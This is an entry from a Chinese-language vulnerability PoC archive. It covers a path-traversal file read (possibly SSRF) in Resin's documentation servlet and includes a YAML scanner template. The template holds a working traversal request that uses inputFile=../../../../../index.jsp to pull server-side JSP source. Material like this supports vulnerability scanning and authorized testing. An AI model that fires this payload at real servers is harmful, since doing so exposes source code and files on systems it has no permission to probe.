---
title: 'resin-inputfile-fileread-or-ssrf: resin inputfile fileread'
cve: ''
severity: 高危
type: ''
vendor: ''
product: resin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/resin-inputfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/2cKmJVgX7V-Jdrg3heGqD-VujqR4hiVnO-aI8bYqVNRr--eu-rJk-t4IMQCj9haMeKr8ea7z0wWj3XpKofV14w
references:
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/resin-inputfile-fileread-or-ssrf.yml
- https://github.com/gakki429/Resin_Attack/blob/master/config/rules.txt
- https://github.com/zhibx/fscan-Intranet/blob/main/plugins/resin-inputfile-fileread-or-ssrf.yml
- https://cve.imfht.com/poc_detail/fd913ddb97d77d419cc76d57803bb1b9d7924059
- https://gitextract.com/qi4L/qscan
---

# resin-inputfile-fileread-or-ssrf: resin inputfile fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2cKmJVgX7V-Jdrg3heGqD-VujqR4hiVnO-aI8bYqVNRr--eu-rJk-t4IMQCj9haMeKr8ea7z0wWj3XpKofV14w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：resin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

resin inputfile fileread or ssrf

## PoC

```yaml
id: resin-inputfile-fileread-or-ssrf

info:
  name: resin inputfile fileread
  author: whynot
  severity: high
  verified: true
  description: |-
    resin inputfile fileread or ssrf
  tags: resin,fileread,ssrf
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=../../../../../index.jsp
    expression: response.status == 200 && response.body.bcontains(bytes("<%@ page session=\"false\" import=\"com.caucho.vfs.*, com.caucho.server.webapp.*\" %>"))
expression: r0()
```

独立文件：[`pocs/2025/2025_resin-inputfile-fileread-or-ssrf-resin-inputfile-fileread.yaml`](../../pocs/2025/2025_resin-inputfile-fileread-or-ssrf-resin-inputfile-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/resin-inputfile-fileread.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/resin-inputfile-fileread-or-ssrf.yml
- https://github.com/gakki429/Resin_Attack/blob/master/config/rules.txt
- https://github.com/zhibx/fscan-Intranet/blob/main/plugins/resin-inputfile-fileread-or-ssrf.yml
- https://cve.imfht.com/poc_detail/fd913ddb97d77d419cc76d57803bb1b9d7924059
- https://gitextract.com/qi4L/qscan
